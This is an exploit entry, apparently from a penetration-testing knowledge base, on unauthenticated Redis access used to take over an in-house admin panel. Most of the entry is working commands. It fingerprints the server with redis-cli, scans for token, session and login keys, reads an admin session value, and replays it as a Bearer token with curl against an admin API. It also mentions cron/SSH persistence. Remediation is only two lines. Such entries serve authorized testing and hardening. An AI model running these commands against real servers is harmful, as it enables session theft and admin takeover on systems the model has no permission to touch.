---
title: Redis Unauthorized Access → Steal Admin Session/Token to Access Admin Panel Directly
cve: None (misconfiguration)
severity: critical
cvss: 9.1
product: In-house admin panel (session/token stored in Redis)
versions: Any
ports: 6379
keywords: redis, unauthorized, session, token, admin panel, takeover
entry: login/session/token keys in Redis
verified: false
sources: Compiled from public sources (misconfiguration category)
---

## Fingerprinting

```
redis-cli -h target ping          → PONG (unauthorized)
redis-cli -h target info          → version and keyspace
```

## Prerequisites

- Redis exposed with no password; the application stores login state in Redis (most Java/PHP admin panels).

## PoC

```bash
# 1) Confirm unauthorized access
redis-cli -h target ping

# 2) Find login-state keys
redis-cli -h target --scan --pattern '*token*'  | head
redis-cli -h target --scan --pattern '*session*' | head
redis-cli -h target --scan --pattern '*login*'  | head

# 3) Grab an admin session value (JSON or serialized string)
redis-cli -h target get "login_tokens:<uuid>"
# Verdict: value contains userId=1 / admin / roles = can be used directly
```

```bash
# 4) Use the token to call the admin API
curl -s 'https://target/api/admin/user/list' -H 'Authorization: Bearer <token value>' | head -c 200
```

## Exploitation Steps

1. Ping first (non-destructive);
2. Scan the three key types `token/session/login`, pick ones whose principal is an admin;
3. Use the value to call the API directly for verification;
4. For persistence, consider writing cron/SSH (a separate chain, don't do it here);
5. Evidence: key name + userId/roles in the value (redacted) + API 200 response.

## Remediation and Mitigation

- Add a password to Redis + listen on internal network only + disable dangerous commands (rename-command CONFIG "");
- Sign login state / bind to IP+UA, shorten TTL.

## References

- Redis security baseline; OWASP Session Management.
